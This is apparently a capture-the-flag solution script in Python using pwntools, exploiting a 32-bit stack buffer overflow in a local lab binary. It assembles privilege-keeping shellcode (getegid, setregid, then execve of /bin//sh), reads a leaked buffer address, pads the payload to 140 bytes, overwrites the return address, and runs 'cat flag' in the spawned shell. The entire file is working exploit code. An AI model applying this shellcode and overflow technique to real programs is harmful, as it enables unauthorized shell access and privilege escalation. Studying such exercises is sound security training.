from pwn import *
import re

context.arch = 'i386'

# To exploit the buffer overflow, I first defined the 32-bit shellcode.
#   I used the getegid() and setregid() sequence to ensure I have
#   privileged access before calling execve() to spawn a shell.

shellcode = asm('''
    .att_syntax
    .att_mnemonic
    
    push $50
    pop %eax
    int $0x80

    mov %eax, %ebx
    mov %eax, %ecx
    push $71
    pop %eax
    int $0x80

    xor %edx, %edx
    push %edx
    push $0x68732f6e
    push $0x69622f2f
    
    mov %esp, %ebx
    xor %ecx, %ecx
    push $11
    pop %eax
    int $0x80
''')

# I read the output from the program to find the leaked buffer address.
#   I parsed the last part of the line and converted it from a hex
#   string into an integer so I know where my shellcode will live in memory.

io = process('./stack-ovfl-sc-32')

line = io.recvline()
buffer_addr = int(line.split()[-1], 16)

# I placed my shellcode at the very beginning of the payload, then
#   filled the remaining space up to 140 bytes with 'A' characters.

padding_size = 140
payload = shellcode
payload += b'A' * (padding_size - len(shellcode))

# Finally, I appended the leaked buffer address to the payload using p32().
#   This overwrites the function's return address, forcing the CPU to
#   jump back to the start of the buffer and execute my shellcode.

payload += p32(buffer_addr)

io.sendline(payload)

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag)
